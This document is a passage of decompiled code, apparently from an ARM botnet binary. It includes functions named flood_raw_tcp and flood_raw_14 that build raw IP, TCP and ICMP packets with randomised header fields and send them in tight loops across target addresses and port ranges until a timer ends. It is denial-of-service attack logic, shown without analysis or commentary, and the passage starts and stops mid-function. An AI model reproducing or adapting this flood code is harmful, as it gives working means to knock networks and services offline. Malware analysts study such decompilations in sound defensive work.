                if ((local_9b0 == 0) || (*(int *)(local_9b0 + iVar9) == 0)) {
                  iVar9 = send(uVar8,iVar5,uVar27,DAT_00014034);
                  if (iVar9 < 1) goto LAB_00014198;
                }
                else {
                  uVar8 = FUN_00031828(*(int *)(local_9b0 + iVar9),iVar5);
                  uVar21 = uVar8 + 2;
                  if (uVar21 != 0) {
                    uVar21 = 1;
                  }
                  if ((uVar21 & uVar8 >> 0x1f) != 0) goto LAB_000139a8;
                }
                goto LAB_0001389c;
              }
              if ((local_8c0[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) == 0) goto LAB_0001389c;
              local_840 = 4;
              FUN_00048248(uVar8,1,4,&local_954,local_988);
              if (local_954 != 0) {
                if (local_954 != 0x73 && local_954 != 0xb) goto LAB_000139a8;
                goto LAB_0001389c;
              }
              uVar21 = param_1[0x40b];
              if (0 < (int)uVar21) {
                memcpy(iVar5,(int)param_1 + 0x29,uVar21);
                uVar27 = uVar21;
                if ((param_1[7] != 0) &&
                   (uVar22 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar21 < (int)uVar22)) {
                  if (param_1[0x42d] == 0) {
                    puVar28 = (undefined1 *)(iVar5 + uVar21);
                    do {
                      FUN_00043da0((int)puVar28 - (int)(iVar5 + uVar21),uVar21);
                      puVar25 = puVar28 + 1;
                      *puVar28 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_05);
                      puVar28 = puVar25;
                      uVar27 = uVar22;
                    } while ((undefined1 *)(uVar22 + iVar5) != puVar25);
                  }
                  else {
                    puVar28 = (undefined1 *)(iVar5 + (uVar21 - 1));
                    do {
                      uVar2 = FUN_0004a714();
                      puVar28 = puVar28 + 1;
                      *puVar28 = uVar2;
                    } while ((undefined1 *)(iVar5 + (uVar22 - 1)) != puVar28);
                    uVar27 = (uint)*(ushort *)((int)param_1 + 0x16);
                  }
                }
LAB_00013958:
                if (local_9b0 != 0) goto LAB_00013964;
LAB_00013ae0:
                iVar10 = send(uVar8,iVar5,uVar27,DAT_000138e0);
                if ((iVar10 < 1) && (piVar12 = (int *)FUN_00045598(), *piVar12 != 0xb)) {
LAB_00013b14:
                  close(uVar8);
                  iVar10 = local_958 + 0x3fffffff;
                  local_958 = local_958 + -1;
                  *(undefined4 *)(iVar4 + iVar9) = *(undefined4 *)(iVar4 + iVar10 * 4);
                  *(undefined4 *)(iVar4 + iVar10 * 4) = 0xffffffff;
                }
                else {
                  if (param_1[0x4f4] == 0) {
                    if (param_1[0x4f1] != 0) goto LAB_0001389c;
                    goto LAB_00013b14;
                  }
LAB_00013b40:
                  local_9ac[iVar24] = '\x01';
                  iVar24 = iVar24 + 1;
                }
                goto LAB_000138a0;
              }
              uVar27 = uVar16;
              if (uVar16 < local_96c) {
                uVar11 = FUN_0004a714();
                FUN_00043da0(uVar11,iVar7);
                uVar27 = extraout_r1_01 + uVar16;
                if ((int)uVar27 < 1) goto LAB_00013958;
              }
              puVar28 = (undefined1 *)(iVar5 + -1);
              do {
                uVar2 = FUN_0004a714();
                puVar25 = puVar28 + (2 - iVar5);
                puVar28 = puVar28 + 1;
                *puVar28 = uVar2;
              } while ((int)puVar25 < (int)uVar27);
              if (local_9b0 == 0) goto LAB_00013ae0;
LAB_00013964:
              iVar10 = *(int *)(local_9b0 + iVar9);
              if (iVar10 == 0) {
                iVar10 = FUN_0003178c(uVar8,0,param_1[0x4eb]);
                if (iVar10 == 0) goto LAB_000139a8;
                *(int *)(local_9b0 + iVar9) = iVar10;
              }
              uVar8 = FUN_00031828(iVar10,iVar5,uVar27);
              uVar21 = uVar8 + 2;
              if (uVar21 != 0) {
                uVar21 = 1;
              }
              if ((uVar21 & uVar8 >> 0x1f) == 0) {
                if (param_1[0x4f4] == 0) {
                  if (param_1[0x4f1] != 0) goto LAB_0001389c;
                  goto LAB_000139a8;
                }
                goto LAB_00013b40;
              }
LAB_000139a8:
              FUN_00013270(iVar4,local_9b0,iVar24,&local_958);
            } while (iVar24 < iVar15);
          }
LAB_00013774:
          FUN_0004f160(&local_840,0);
          iVar24 = local_958;
          if (((int)(uint)(local_840 == local_990) <=
               (int)(local_83c - (local_98c + (uint)(local_840 < local_990)))) &&
             (local_990 = local_840, local_98c = local_83c, 0 < local_958)) {
            iVar7 = 0;
            do {
              while (iVar9 = FUN_00049a20(*(undefined4 *)(iVar4 + iVar7 * 4),&local_954,1,0x42),
                    iVar9 != 0) {
                iVar7 = iVar7 + 1;
                if (iVar24 <= iVar7) {
                  local_990 = local_840;
                  local_98c = local_83c;
                  goto LAB_0001358c;
                }
              }
              FUN_00013270(iVar4,local_9b0,iVar7,&local_958);
              iVar24 = local_958;
            } while (iVar7 < local_958);
            local_990 = local_840;
            local_98c = local_83c;
          }
        }
      } while( true );
    }
  }
  else {
    local_9b0 = FUN_000459d4(0x4000,4);
    if (iVar5 == 0 || iVar4 == 0) goto LAB_00013a40;
    if (local_9b0 != 0) goto LAB_00013488;
  }
  local_9b0 = 0;
  goto LAB_00013a40;
LAB_00014018:
  thunk_FUN_000463a8(pcVar29);
  goto LAB_000139f4;
LAB_000139e8:
  thunk_FUN_000463a8(local_9ac);
LAB_000139f4:
  if (0 < iVar24) {
    piVar12 = (int *)(iVar4 + -4);
    iVar15 = 0;
    do {
      piVar12 = piVar12 + 1;
      iVar26 = *piVar12;
      if (iVar26 != -1) {
        if ((local_9b0 != 0) && (*(int *)(local_9b0 + iVar15 * 4) != 0)) {
          FUN_0003187c();
        }
        close(iVar26);
      }
      iVar15 = iVar15 + 1;
    } while (iVar15 != iVar24);
  }
LAB_00013a40:
  thunk_FUN_000463a8(iVar4);
  thunk_FUN_000463a8(iVar5);
  thunk_FUN_000463a8(local_9b0);
  return;
}

/* ==== flood_raw_tcp  @0x000160d8 ==== */
undefined4 flood_raw_tcp(int param_1)

{
  char cVar1;
  int iVar2;
  undefined1 uVar3;
  ushort uVar4;
  undefined2 uVar5;
  short sVar6;
  int iVar7;
  uint uVar8;
  undefined4 uVar9;
  int iVar10;
  undefined4 uVar11;
  ushort uVar12;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int extraout_r1_05;
  ushort uVar13;
  uint uVar14;
  uint extraout_r2;
  uint uVar15;
  byte bVar16;
  ushort uVar17;
  uint uVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  uint uVar23;
  undefined1 *puVar24;
  int *piVar25;
  uint uVar26;
  uint uVar27;
  uint uVar28;
  undefined1 *puVar29;
  uint uVar30;
  int iVar31;
  undefined4 *puVar32;
  int iVar33;
  ushort uVar34;
  ushort uVar35;
  bool bVar36;
  longlong lVar37;
  undefined8 uVar38;
  int local_6dc;
  int local_6cc;
  uint local_6c8;
  uint local_6c4;
  uint local_6b4;
  uint local_6b0;
  undefined4 local_694;
  undefined4 local_690;
  undefined4 local_68c;
  undefined4 local_688;
  undefined4 local_684;
  undefined4 local_680;
  undefined4 local_67c;
  undefined4 uStack_678;
  undefined4 uStack_674;
  undefined2 local_670 [4];
  char local_668;
  undefined1 local_667;
  short local_666;
  undefined4 local_664;
  undefined4 local_660;
  undefined2 local_65c;
  undefined2 local_65a;
  undefined4 local_658;
  undefined4 local_654;
  ushort local_650;
  undefined2 local_64e;
  short local_64c;
  undefined2 local_64a;
  undefined1 auStack_648 [1564];
  
  if (param_1 == 0) {
    return 0;
  }
  iVar7 = socket(2,3,6);
  if (iVar7 < 0) {
    return 0;
  }
  local_694 = 1;
  setsockopt(iVar7,0,3,&local_694,4);
  local_6b4 = (uint)*(ushort *)(param_1 + 0x18);
  if ((local_6b4 == 0) && (local_6b4 = (uint)*(ushort *)(param_1 + 0x16), local_6b4 == 0)) {
    uVar14 = (uint)*(ushort *)(param_1 + 0x1a);
    if (uVar14 == 0) {
      local_6b0 = 0x28;
      local_6b4 = 0x28;
      local_6c4 = 0x28;
      goto LAB_00016204;
    }
    local_6c4 = 0x28;
LAB_000161d8:
    local_6b4 = uVar14;
  }
  else {
    uVar14 = (uint)*(ushort *)(param_1 + 0x1a);
    local_6c4 = local_6b4;
    if (local_6b4 < 0x28) {
      local_6c4 = 0x28;
    }
    if (uVar14 != 0) goto LAB_000161d8;
  }
  if ((int)DAT_000171b0 <= (int)local_6b4) {
    local_6b4 = DAT_000171b0;
  }
  if ((int)local_6b4 < 0x28) {
    local_6b4 = 0x28;
  }
  local_6b0 = local_6b4;
  if ((int)local_6b4 < (int)local_6c4) {
    local_6b0 = local_6c4;
  }
LAB_00016204:
  uVar13 = *(ushort *)(param_1 + 0x13c0);
  if (uVar13 == 0) {
    uVar12 = 1;
    uVar4 = 0;
    uVar13 = 0;
    uVar17 = 0;
    uVar34 = 0;
    uVar35 = 0;
  }
  else {
    uVar35 = uVar13 >> 1 & 1;
    uVar12 = uVar13 >> 4 & 1;
    uVar4 = uVar13 >> 3 & 1;
    uVar34 = uVar13 >> 2 & 1;
    uVar17 = uVar13 & 1;
    uVar13 = uVar13 >> 5 & 1;
  }
  local_650 = uVar17 << 8 | 0x50 | uVar35 << 9 | uVar34 << 10 | uVar4 << 0xb | uVar12 << 0xc |
              uVar13 << 0xd | local_650 & (ushort)DAT_00017188;
  uVar14 = *(uint *)(param_1 + 0x1104) & ~((int)*(uint *)(param_1 + 0x1104) >> 0x1f);
  local_65a = *(undefined2 *)(param_1 + 2);
  local_68c = *(undefined4 *)(param_1 + 4);
  local_690 = CONCAT22(local_65a,2);
  uVar30 = *(uint *)(param_1 + 0x1100);
  local_684 = 0;
  local_670[0] = 0x45;
  local_667 = 6;
  local_688 = 0;
  local_670[3] = 0;
  local_654 = 0;
  local_64a = 0;
  local_660 = local_68c;
  lVar37 = time();
  lVar37 = lVar37 + (ulonglong)*(uint *)(param_1 + 0x10);
  uVar18 = (uint)lVar37;
  iVar19 = (int)((ulonglong)lVar37 >> 0x20);
  iVar20 = *(int *)(param_1 + 0x10f8);
  iVar21 = iVar20;
  if (iVar20 < 1) {
    iVar21 = 1;
  }
  uVar8 = FUN_00049a0c(*(undefined2 *)(param_1 + 2));
  iVar2 = DAT_0001718c;
  uVar22 = *(uint *)(param_1 + 0x10fc);
  if ((int)*(uint *)(param_1 + 0x10fc) <= (int)uVar8) {
    uVar22 = uVar8;
  }
  uVar23 = uVar30 & ~((int)uVar30 >> 0x1f);
  if (*(char *)(param_1 + 0x28) == '\0') {
    if (*(char *)(param_1 + 0x14) != '\0') {
      puVar24 = (undefined1 *)(DAT_0001718c + 0x16937);
      piVar25 = (int *)(DAT_00017190 + 0x16374);
      do {
        uVar38 = time(0);
        iVar10 = (int)((ulonglong)uVar38 >> 0x20);
        bVar36 = (uint)uVar38 < uVar18;
        if ((int)(iVar10 - (iVar19 + (uint)bVar36)) < 0 ==
            (SBORROW4(iVar10,iVar19) != SBORROW4(iVar10 - iVar19,(uint)bVar36))) break;
        uVar27 = local_6c4;
        if ((int)local_6c4 < (int)local_6b4) {
          uVar9 = FUN_0004a714();
          FUN_00043da0(uVar9,(local_6b0 + 1) - local_6c4);
          uVar27 = extraout_r1 + local_6c4;
        }
        uVar26 = *(uint *)(param_1 + 0x102c);
        if ((int)uVar26 < 1) {
          uVar15 = DAT_000171b0;
          if ((int)uVar27 < (int)DAT_000171b0) {
            uVar15 = uVar27;
          }
          if (*piVar25 == 0) {
            puVar29 = (undefined1 *)(iVar2 + 0x1635b);
            do {
              uVar3 = FUN_0004a714();
              puVar29 = puVar29 + 1;
              *puVar29 = uVar3;
            } while (puVar29 != puVar24);
            *(undefined4 *)(DAT_00017194 + 0x1641c) = 1;
          }
          memcpy(auStack_648,DAT_00017198 + 0x1642c,uVar15);
        }
        else {
          if ((int)DAT_000171b0 <= (int)uVar26) {
            uVar26 = DAT_000171b0;
          }
          memcpy(auStack_648,param_1 + 0x29,uVar26);
          uVar15 = uVar26;
          if ((*(int *)(param_1 + 0x1c) != 0) &&
             (uVar27 = (uint)*(ushort *)(param_1 + 0x16), (int)uVar26 < (int)uVar27)) {
            if ((int)DAT_000171b0 <= (int)uVar27) {
              uVar27 = DAT_000171b0;
            }
            uVar15 = uVar27;
            if (*(int *)(param_1 + 0x10b4) == 0) {
              if ((int)uVar26 < (int)uVar27) {
                puVar29 = (undefined1 *)((int)local_670 + uVar26 + 0x27);
                iVar10 = 0;
                do {
                  FUN_00043da0(iVar10,uVar26);
                  iVar10 = iVar10 + 1;
                  puVar29 = puVar29 + 1;
                  *puVar29 = *(undefined1 *)(param_1 + 0x29 + extraout_r1_02);
                } while (iVar10 != uVar27 - uVar26);
              }
            }
            else if ((int)uVar26 < (int)uVar27) {
              puVar29 = (undefined1 *)((int)local_670 + uVar26 + 0x27);
              do {
                uVar3 = FUN_0004a714();
                puVar29 = puVar29 + 1;
                *puVar29 = uVar3;
              } while (puVar29 != auStack_648 + (uVar27 - 1));
            }
          }
        }
        local_670[1] = htons(uVar15 + 0x28 & 0xffff);
        uVar5 = FUN_0004a714();
        local_670[2] = htons(uVar5);
        iVar10 = FUN_0004a714();
        bVar16 = (byte)iVar10 & 0x3f;
        if (iVar10 < 1) {
          bVar16 = -(-(byte)iVar10 & 0x3f);
        }
        local_668 = bVar16 + 0x40;
        local_6dc = 0;
        do {
          if (iVar20 < 2) {
            uVar9 = *(undefined4 *)(param_1 + 4);
          }
          else {
            uVar9 = *(undefined4 *)(param_1 + 0x10b8 + local_6dc * 4);
          }
          uVar27 = uVar8;
          do {
            local_68c = uVar9;
            local_660 = uVar9;
            local_65a = htons(uVar27 & 0xffff);
            uVar5 = htons(uVar27 & 0xffff);
            local_690 = CONCAT22(uVar5,(undefined2)local_690);
            local_664 = FUN_00031de0(param_1 + 0x1108);
            sVar6 = *(short *)(param_1 + 0x20);
            if (sVar6 == 0) {
              sVar6 = FUN_0004a714();
            }
            local_65c = htons(sVar6);
            FUN_0004a714();
            local_658 = FUN_00048330();
            iVar10 = FUN_0004a714();
            local_64e = htons(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_0001719c >>
                                                    0x2d) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U &
                                     0xffff);
            local_666 = 0;
            local_64c = 0;
            local_666 = FUN_0001b74c(local_670,0x14);
            local_64c = FUN_0001b7bc(&local_65c,uVar15 + 0x14,local_664,local_660,6);
            sendto(iVar7,local_670,uVar15 + 0x28,0x4000,&local_690,0x10);
            if (0 < (int)uVar30) {
              uVar26 = uVar23;
              if ((int)uVar23 < (int)uVar14) {
                uVar11 = FUN_0004a714(uVar23);
                FUN_00043da0(uVar11,(uVar14 + 1) - uVar23);
                uVar26 = extraout_r1_00 + uVar23;
              }
              FUN_0004f504(uVar26);
            }
            uVar27 = uVar27 + 1;
          } while ((int)uVar27 <= (int)uVar22);
          local_6dc = local_6dc + 1;
        } while (iVar21 != local_6dc);
      } while (*(char *)(param_1 + 0x14) != '\0');
    }
  }
  else {
    uVar27 = FUN_000499e8(*(undefined4 *)(param_1 + 0x24));
    iVar2 = DAT_000171a0;
    cVar1 = *(char *)(param_1 + 0x28);
    uVar15 = extraout_r2;
    uVar26 = uVar27;
    if (cVar1 != ' ') {
      uVar26 = -1 << (uint)(byte)(0x20 - cVar1);
      uVar15 = ~uVar26 | uVar27;
      uVar27 = uVar27 & uVar26;
      uVar26 = local_6c8;
    }
    local_6c8 = uVar26;
    if (cVar1 != ' ') {
      local_6c8 = uVar15;
    }
    local_680 = local_690;
    local_67c = local_68c;
    uStack_678 = local_688;
    uStack_674 = local_684;
    if (*(char *)(param_1 + 0x14) != '\0') {
      puVar24 = (undefined1 *)(DAT_000171a0 + 0x16d0b);
      piVar25 = (int *)(DAT_000171a4 + 0x16748);
      do {
        uVar38 = time(0);
        iVar10 = (int)((ulonglong)uVar38 >> 0x20);
        bVar36 = (uint)uVar38 < uVar18;
        if ((int)(iVar10 - (iVar19 + (uint)bVar36)) < 0 ==
            (SBORROW4(iVar10,iVar19) != SBORROW4(iVar10 - iVar19,(uint)bVar36))) break;
        uVar26 = local_6c4;
        if ((int)local_6c4 < (int)local_6b4) {
          uVar9 = FUN_0004a714();
          FUN_00043da0(uVar9,(local_6b0 + 1) - local_6c4);
          uVar26 = extraout_r1_01 + local_6c4;
        }
        uVar15 = *(uint *)(param_1 + 0x102c);
        if ((int)uVar15 < 1) {
          uVar28 = DAT_000171b0;
          if ((int)uVar26 < (int)DAT_000171b0) {
            uVar28 = uVar26;
          }
          if (*piVar25 == 0) {
            puVar29 = (undefined1 *)(iVar2 + 0x1672f);
            do {
              uVar3 = FUN_0004a714();
              puVar29 = puVar29 + 1;
              *puVar29 = uVar3;
            } while (puVar29 != puVar24);
            *(undefined4 *)(DAT_000171a8 + 0x167fc) = 1;
          }
          memcpy(auStack_648,DAT_000171ac + 0x1680c,uVar28);
        }
        else {
          if ((int)DAT_000171b0 <= (int)uVar15) {
            uVar15 = DAT_000171b0;
          }
          memcpy(auStack_648,param_1 + 0x29,uVar15);
          uVar28 = uVar15;
          if ((*(int *)(param_1 + 0x1c) != 0) &&
             (uVar26 = (uint)*(ushort *)(param_1 + 0x16), (int)uVar15 < (int)uVar26)) {
            if ((int)DAT_000171b0 <= (int)uVar26) {
              uVar26 = DAT_000171b0;
            }
            uVar28 = uVar26;
            if (*(int *)(param_1 + 0x10b4) == 0) {
              if ((int)uVar15 < (int)uVar26) {
                puVar29 = (undefined1 *)((int)local_670 + uVar15 + 0x27);
                iVar10 = 0;
                do {
                  FUN_00043da0(iVar10,uVar15);
                  iVar10 = iVar10 + 1;
                  puVar29 = puVar29 + 1;
                  *puVar29 = *(undefined1 *)(param_1 + 0x29 + extraout_r1_03);
                } while (iVar10 != uVar26 - uVar15);
              }
            }
            else if ((int)uVar15 < (int)uVar26) {
              puVar29 = (undefined1 *)((int)local_670 + uVar15 + 0x27);
              do {
                uVar3 = FUN_0004a714();
                puVar29 = puVar29 + 1;
                *puVar29 = uVar3;
              } while (auStack_648 + (uVar26 - 1) != puVar29);
            }
          }
        }
        uVar26 = uVar28 + 0x28;
        local_670[1] = htons(uVar26 & 0xffff);
        if (*(char *)(param_1 + 0x28) == ' ') {
          local_67c = FUN_00048330(uVar27);
          local_660 = local_67c;
          uVar5 = FUN_0004a714();
          local_670[2] = htons(uVar5);
          local_664 = FUN_00031de0(param_1 + 0x1108);
          iVar10 = FUN_0004a714();
          bVar16 = (byte)iVar10 & 0x3f;
          sVar6 = *(short *)(param_1 + 0x20);
          if (iVar10 < 1) {
            bVar16 = -(-(byte)iVar10 & 0x3f);
          }
          local_668 = bVar16 + 0x40;
          if (sVar6 == 0) {
            sVar6 = FUN_0004a714();
          }
          local_65c = htons(sVar6);
          iVar33 = uVar28 + 0x14;
          FUN_0004a714();
          local_658 = FUN_00048330();
          iVar10 = FUN_0004a714();
          local_64e = htons(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_0001719c >> 0x2d
                                                  ) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U & 0xffff)
          ;
          local_666 = 0;
          local_64c = 0;
          local_666 = FUN_0001b74c(local_670,0x14);
          local_64c = FUN_0001b7bc(&local_65c,iVar33,local_664,local_660,6);
          uVar9 = sendto(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
          if (1 < iVar20) {
            puVar32 = (undefined4 *)(param_1 + 0x10bc);
            local_6cc = 1;
            do {
              uVar15 = uVar8;
              do {
                local_67c = *puVar32;
                local_660 = local_67c;
                local_65a = htons(uVar15 & 0xffff);
                local_664 = FUN_00031de0(param_1 + 0x1108);
                sVar6 = *(short *)(param_1 + 0x20);
                if (sVar6 == 0) {
                  uVar5 = FUN_0004a714();
                  local_65c = htons(uVar5);
                  local_666 = sVar6;
                  local_64c = sVar6;
                  local_666 = FUN_0001b74c(local_670,0x14);
                  local_64c = FUN_0001b7bc(&local_65c,iVar33,local_664,local_660,6);
                }
                else {
                  local_65c = htons(sVar6);
                  local_666 = 0;
                  local_64c = 0;
                  local_666 = FUN_0001b74c(local_670,0x14);
                  local_64c = FUN_0001b7bc(&local_65c,iVar33,local_664,local_660,6);
                }
                uVar15 = uVar15 + 1;
                uVar9 = sendto(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
              } while ((int)uVar15 <= (int)uVar22);
              local_6cc = local_6cc + 1;
              puVar32 = puVar32 + 1;
            } while (local_6cc < iVar21);
          }
LAB_00016eb4:
          if (0 < (int)uVar30) {
            uVar26 = uVar23;
            if ((int)uVar23 < (int)uVar14) {
              uVar9 = FUN_0004a714(uVar9);
              FUN_00043da0(uVar9,(uVar14 + 1) - uVar23);
              uVar26 = extraout_r1_04 + uVar23;
            }
            FUN_0004f504(uVar26);
          }
        }
        else {
          if (*(char *)(param_1 + 0x28) == '\x1f') {
            local_67c = FUN_00048330(uVar27);
            local_660 = local_67c;
            uVar5 = FUN_0004a714();
            local_670[2] = htons(uVar5);
            iVar33 = param_1 + 0x1108;
            local_664 = FUN_00031de0(iVar33);
            iVar10 = FUN_0004a714();
            bVar16 = (byte)iVar10 & 0x3f;
            sVar6 = *(short *)(param_1 + 0x20);
            if (iVar10 < 1) {
              bVar16 = -(-(byte)iVar10 & 0x3f);
            }
            local_668 = bVar16 + 0x40;
            if (sVar6 == 0) {
              sVar6 = FUN_0004a714();
            }
            local_65c = htons(sVar6);
            iVar31 = uVar28 + 0x14;
            FUN_0004a714();
            local_658 = FUN_00048330();
            iVar10 = FUN_0004a714();
            local_64e = htons(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_0001719c >>
                                                    0x2d) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U &
                                     0xffff);
            local_666 = 0;
            local_64c = 0;
            local_666 = FUN_0001b74c(local_670,0x14);
            local_64c = FUN_0001b7bc(&local_65c,iVar31,local_664,local_660,6);
            uVar9 = sendto(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
            if (0 < (int)uVar30) {
              uVar15 = uVar23;
              if ((int)uVar23 < (int)uVar14) {
                uVar9 = FUN_0004a714(uVar9);
                FUN_00043da0(uVar9,(uVar14 + 1) - uVar23);
                uVar15 = extraout_r1_05 + uVar23;
              }
              FUN_0004f504(uVar15);
            }
            local_67c = FUN_00048330(local_6c8);
            local_660 = local_67c;
            uVar5 = FUN_0004a714();
            local_670[2] = htons(uVar5);
            local_664 = FUN_00031de0(iVar33);
            iVar10 = FUN_0004a714();
            bVar16 = (byte)iVar10 & 0x3f;
            if (iVar10 < 1) {
              bVar16 = -(-(byte)iVar10 & 0x3f);
            }
            local_668 = bVar16 + 0x40;
            sVar6 = *(short *)(param_1 + 0x20);
            if (sVar6 == 0) {
              sVar6 = FUN_0004a714();
            }
            local_65c = htons(sVar6);
            FUN_0004a714();
            local_658 = FUN_00048330();
            iVar10 = FUN_0004a714();
            local_64e = htons(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_0001719c >>
                                                    0x2d) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U &
                                     0xffff);
            local_666 = 0;
            local_64c = 0;
            local_666 = FUN_0001b74c(local_670,0x14);
            local_64c = FUN_0001b7bc(&local_65c,iVar31,local_664,local_660,6);
            uVar9 = sendto(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
            if (1 < iVar20) {
              puVar32 = (undefined4 *)(param_1 + 0x10bc);
              local_6cc = 1;
              do {
                uVar15 = uVar8;
                do {
                  local_67c = *puVar32;
                  local_660 = local_67c;
                  local_65a = htons(uVar15 & 0xffff);
                  local_664 = FUN_00031de0(iVar33);
                  sVar6 = *(short *)(param_1 + 0x20);
                  if (sVar6 == 0) {
                    uVar5 = FUN_0004a714();
                    local_65c = htons(uVar5);
                    local_666 = sVar6;
                    local_64c = sVar6;
                    local_666 = FUN_0001b74c(local_670,0x14);
                    local_64c = FUN_0001b7bc(&local_65c,iVar31,local_664,local_660,6);
                  }
                  else {
                    local_65c = htons();
                    local_666 = 0;
                    local_64c = 0;
                    local_666 = FUN_0001b74c(local_670,0x14);
                    local_64c = FUN_0001b7bc(&local_65c,iVar31,local_664,local_660,6);
                  }
                  uVar15 = uVar15 + 1;
                  uVar9 = sendto(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
                } while ((int)uVar15 <= (int)uVar22);
                local_6cc = local_6cc + 1;
                puVar32 = puVar32 + 1;
              } while (local_6cc < iVar21);
            }
            goto LAB_00016eb4;
          }
          if (uVar27 + 1 < local_6c8) {
            uVar15 = uVar27 + 1;
            do {
              local_67c = FUN_00048330(uVar15);
              uVar15 = uVar15 + 1;
              local_660 = local_67c;
              uVar5 = FUN_0004a714();
              local_670[2] = htons(uVar5);
              local_664 = FUN_00031de0(param_1 + 0x1108);
              iVar10 = FUN_0004a714();
              bVar16 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar16 = -(-(byte)iVar10 & 0x3f);
              }
              local_668 = bVar16 + 0x40;
              sVar6 = *(short *)(param_1 + 0x20);
              if (sVar6 == 0) {
                sVar6 = FUN_0004a714();
              }
              local_65c = htons(sVar6);
              FUN_0004a714();
              local_658 = FUN_00048330();
              iVar10 = FUN_0004a714();
              local_64e = htons(iVar10 + ((int)((longlong)iVar10 * (longlong)DAT_0001719c >>
                                                      0x2d) - (iVar10 >> 0x1f)) * -0xfbff + 0x400U &
                                       0xffff);
              local_666 = 0;
              local_64c = 0;
              local_666 = FUN_0001b74c(local_670,0x14);
              local_64c = FUN_0001b7bc(&local_65c,uVar28 + 0x14,local_664,local_660,6);
              sendto(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
            } while (uVar15 < local_6c8);
          }
          if (1 < iVar20) {
            puVar32 = (undefined4 *)(param_1 + 0x10bc);
            local_6cc = 1;
            do {
              uVar15 = uVar8;
              do {
                local_67c = *puVar32;
                local_660 = local_67c;
                local_65a = htons(uVar15 & 0xffff);
                local_664 = FUN_00031de0(param_1 + 0x1108);
                if (*(short *)(param_1 + 0x20) == 0) {
                  uVar5 = FUN_0004a714();
                  local_65c = htons(uVar5);
                }
                else {
                  local_65c = htons();
                }
                local_64c = 0;
                local_666 = local_64c;
                local_666 = FUN_0001b74c(local_670,0x14);
                uVar15 = uVar15 + 1;
                local_64c = FUN_0001b7bc(&local_65c,uVar28 + 0x14,local_664,local_660,6);
                sendto(iVar7,local_670,uVar26,0x4000,&local_680,0x10);
              } while ((int)uVar15 <= (int)uVar22);
              local_6cc = local_6cc + 1;
              puVar32 = puVar32 + 1;
            } while (local_6cc < iVar21);
          }
        }
      } while (*(char *)(param_1 + 0x14) != '\0');
    }
  }
  close(iVar7);
  return 0;
}

/* ==== flood_raw_14  @0x00011cb0 ==== */
undefined4 flood_raw_14(undefined4 *param_1)

{
  undefined1 uVar1;
  undefined2 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int iVar6;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int iVar7;
  int iVar8;
  uint uVar9;
  byte bVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  uint uVar14;
  undefined1 *puVar15;
  int iVar16;
  uint uVar17;
  int iVar18;
  undefined1 *puVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  undefined4 *puVar23;
  undefined4 *puVar24;
  short sVar25;
  bool bVar26;
  longlong lVar27;
  undefined8 uVar28;
  uint local_6b8;
  uint local_6b4;
  uint local_6b0;
  uint local_6a0;
  uint local_69c;
  uint local_694;
  undefined4 local_684;
  undefined4 local_680;
  undefined4 local_67c;
  undefined4 uStack_678;
  undefined4 uStack_674;
  undefined1 local_670 [2];
  undefined2 local_66e;
  undefined2 local_66c;
  char local_668;
  undefined1 local_667;
  undefined2 local_666;
  undefined4 local_664;
  undefined4 local_660;
  undefined1 local_65c [2];
  undefined2 local_65a;
  undefined2 local_658;
  undefined2 local_656;
  undefined1 auStack_654 [1576];
  
  if ((param_1 != (undefined4 *)0x0) && (iVar3 = socket(2,3,1), -1 < iVar3)) {
    local_684 = 1;
    iVar4 = setsockopt(iVar3,0,3,&local_684,4);
    if (-1 < iVar4) {
      local_6b4 = (uint)*(ushort *)(param_1 + 6);
      if ((local_6b4 == 0) && (local_6b4 = (uint)*(ushort *)((int)param_1 + 0x16), local_6b4 == 0))
      {
        local_6b4 = 0x38;
      }
      else if ((int)DAT_00012a28 <= (int)local_6b4) {
        local_6b4 = DAT_00012a28;
      }
      local_6a0 = (uint)*(ushort *)((int)param_1 + 0x1a);
      if (local_6a0 == 0) {
        local_69c = local_6b4;
        local_6a0 = local_6b4;
      }
      else {
        if ((int)DAT_00012a28 <= (int)local_6a0) {
          local_6a0 = DAT_00012a28;
        }
        local_69c = local_6a0;
        if ((int)local_6a0 <= (int)local_6b4) {
          local_69c = local_6b4;
        }
      }
      memset(local_670,0,0x640);
      local_660 = param_1[1];
      local_670[0] = 0x45;
      local_667 = 1;
      local_65c[0] = 8;
      local_658 = htons(DAT_00012a2c);
      uVar21 = param_1[0x440];
      uVar11 = param_1[0x441] & ~((int)param_1[0x441] >> 0x1f);
      local_656 = 0;
      local_65a = 0;
      lVar27 = time();
      iVar4 = DAT_00012a30;
      iVar7 = param_1[0x43e];
      uVar12 = (uint)(lVar27 + (ulonglong)(uint)param_1[4]);
      iVar13 = (int)(lVar27 + (ulonglong)(uint)param_1[4] >> 0x20);
      iVar8 = iVar7;
      if (iVar7 < 1) {
        iVar8 = 1;
      }
      uVar9 = uVar21 & ~((int)uVar21 >> 0x1f);
      if (*(char *)(param_1 + 10) == '\0') {
        if (*(char *)(param_1 + 5) != '\0') {
          puVar19 = (undefined1 *)(DAT_00012a30 + 0x123f7);
          sVar25 = 0;
          do {
            uVar28 = time(0);
            iVar6 = (int)((ulonglong)uVar28 >> 0x20);
